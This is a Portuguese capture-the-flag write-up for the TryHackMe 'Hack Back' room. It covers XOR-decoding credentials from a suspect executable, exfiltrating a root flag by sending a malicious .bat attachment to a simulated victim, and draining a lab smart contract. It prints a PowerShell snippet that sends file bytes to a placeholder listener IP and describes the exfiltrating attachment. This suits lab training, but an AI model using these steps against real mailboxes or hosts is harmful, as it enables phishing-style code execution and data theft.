# Hack Back

Sala: [Hack Back](https://tryhackme.com/room/hackback) · Categoria: Challenge · Dificuldade: Hard

Esta sala usa três Lab Machines, uma por ato. Iniciar a máquina seguinte encerra a anterior. Use a Kali conectada à VPN para a análise; se a VPN estiver no Windows, os listeners precisam escutar no IP dessa VPN, que é alcançável pelas máquinas do laboratório.

## Ato I - preparação da análise

Inicie a Lab Machine da tarefa 1 e abra o desktop Windows no painel da sala ou por RDP com as credenciais mostradas ali. No PowerShell da VM, localize o executável suspeito:

```powershell
Get-ChildItem C:\Users\Administrator -Recurse -File -Filter simpleServer.exe |
  Select-Object -ExpandProperty FullName
```

Para analisá-lo na Kali, copie o arquivo da VM para sua máquina. Se a VPN estiver no Windows, abra nele o [receptor TCP](scripts/hackback_receive.ps1), vinculado ao IP da VPN:

```powershell
.\scripts\hackback_receive.ps1 -BindAddress '<IP_DA_VPN>' `
  -Port 18085 -OutputFile 'C:\Temp\simpleServer.exe'
```

Na VM do ato I, envie os bytes ao receptor. Ajuste o caminho do executável conforme a busca anterior:

```powershell
$c = [Net.Sockets.TcpClient]::new('<IP_DA_VPN>', 18085)
$s = $c.GetStream()
$b = [IO.File]::ReadAllBytes('C:\Users\Administrator\simpleServer.exe')
$s.Write($b, 0, $b.Length)
$c.Close()
```

## Tarefa 1, pergunta 1 - Are there any credentials present on the suspicious file? If yes, what is the username/email?

Confirme que o arquivo copiado é um PE de 64 bits e liste as strings. Depois examine as referências às strings no código:

```bash
file simpleServer.exe
rabin2 -zz simpleServer.exe | grep -E 'ljf|4hQm|email'
r2 -A -q -c 'e scr.color=false; pdf @ fcn.1400017e0' simpleServer.exe
r2 -A -q -c 'e scr.color=false; pdf @ fcn.140001640' simpleServer.exe
```

A função `fcn.140001640` percorre cada byte e aplica XOR com `5`. Em `fcn.1400017e0`, identifique a string passada como endereço da conta. Decodifique a string que você extraiu do próprio binário:

```python
codificado = '<STRING_OBFUSCADA_DO_EMAIL>'
print(''.join(chr(ord(c) ^ 5) for c in codificado))
```

O resultado tem o formato de um endereço de e-mail e responde à primeira pergunta.

Resposta: `phi...`

## Tarefa 1, pergunta 2 - Are there any credentials present on the suspicious file? If yes, what is the password?

Na mesma função de coordenação, há uma segunda chamada de rede com um literal diferente do e-mail. Extraia esse literal pelo `r2` ou pelo `rabin2`. A função não o decodifica antes de enviá-lo; aplique a mesma operação XOR com `5` localmente, como na pergunta anterior. O resultado é a senha da conta identificada na pergunta 1. Confirme-a no serviço IMAP da máquina do ato II, quando ela for iniciada:

```bash
curl -sS -u '<EMAIL>:<SENHA>' 'imap://<IP_DA_VM_DO_ATO_II>/'
```

Uma lista de pastas como `INBOX` e `Sent` confirma a autenticação.

Resposta: `1mT...`

## Tarefa 2, pergunta 1 - What is the root flag?

Inicie a Lab Machine da tarefa 2. Ela leva alguns minutos para iniciar. Verifique SMTP, IMAP e HTTP:

```bash
IP='<IP_DA_VM_DO_ATO_II>'
nmap -Pn -n -sT -sV -p25,80,143,587 "$IP"
curl -sI "http://$IP/mail/"
```

Abra `http://<IP_DA_VM_DO_ATO_II>/mail/` e entre com as credenciais recuperadas no ato I. A caixa de entrada contém uma mensagem de `boss@berrybears.ioc` pedindo uma chave. Responda primeiro com uma mensagem simples. A resposta automática do boss confirma que essa conversa é monitorada. Para provar que ele executa anexos, use a opção de anexo do webmail com um arquivo `.bat` que faça uma requisição HTTP curta à sua VPN. A resposta `Let me have a look!` e a requisição no listener confirmam a execução. Faça isso somente na VM temporária da sala.

Inicie no Windows o [listener HTTP](scripts/hackback_flag_listener.ps1) e, na Kali, gere o anexo com o [gerador](scripts/hackback_make_payload.py):

```powershell
.\scripts\hackback_flag_listener.ps1 -BindAddress '<IP_DA_VPN>' -Port 18086
```

```bash
python3 scripts/hackback_make_payload.py '<IP_DA_VPN>' --port 18086 \
  --output wallet_key.bat
```

Responda à mensagem do boss no webmail, anexe `wallet_key.bat` e envie. Aguarde a execução. O gerador faz o anexo ler `C:\Users\Administrator\Desktop\root.txt` e solicitar `/flag?x=...` ao listener. Decodifique o parâmetro `x` da URL; ele inclui a identidade do processo e o conteúdo da flag. Envie somente a flag à pergunta e confirme o progresso de 75%.

Resposta: `THM{TIM...}`

## Tarefa 3, pergunta 1 - What is the final flag?

Inicie a Lab Machine da tarefa 3. Aguarde a porta web e o JSON-RPC responderem. A página da instância expõe `/challenge` com o endereço do contrato e a carteira temporária, `/challenge/source` com o Solidity codificado em Base64, e o nó JSON-RPC na porta `8545`:

```bash
IP='<IP_DA_VM_DO_ATO_III>'
curl -s "http://$IP/challenge"
curl -s "http://$IP/challenge/source" |
  python3 -c 'import sys,json,base64; print(base64.b64decode(json.load(sys.stdin)[0]).decode())'
```

Leia o código obtido **da sua instância**. A função `isSolved()` verifica se o saldo do `owner` chegou a zero. A função `transfer(string,uint256)` compara o hash de um literal com o hash de `decode(strBytes, chave)`, sendo `decode` um XOR por byte. Inverta o XOR para descobrir o argumento de `transfer` e transfira exatamente o saldo atual do proprietário. O [auxiliar de contrato](scripts/hackback_contract.py) extrai o literal e a chave do código, consulta o saldo e valida a chamada antes de assinar a transação com a carteira temporária fornecida pelo próprio laboratório:

```bash
python3 scripts/hackback_contract.py "$IP"
python3 scripts/hackback_contract.py "$IP" --submit
```

O primeiro comando é uma inspeção sem alteração; confira que o contrato e o saldo correspondem ao código mostrado na página. O segundo transmite a transação, confirma `isSolved() == true` e lê a flag em `/challenge/solve`. Envie-a à pergunta final, confirme 100% e encerre a VM.

Resposta: `THM{hel...}`

## Arquivos auxiliares

| Arquivo | Uso |
| --- | --- |
| [hackback_receive.ps1](scripts/hackback_receive.ps1) | Recebe o executável do ato I pelo IP da VPN do Windows para análise local. |
| [hackback_flag_listener.ps1](scripts/hackback_flag_listener.ps1) | Registra a requisição HTTP que comprova a execução e contém a flag lida da VM. |
| [hackback_make_payload.py](scripts/hackback_make_payload.py) | Gera o anexo `.bat` com IP e porta da sua VPN, sem valores de instância fixos. |
| [hackback_contract.py](scripts/hackback_contract.py) | Examina o Solidity da instância e executa a transferência que satisfaz `isSolved()`. |
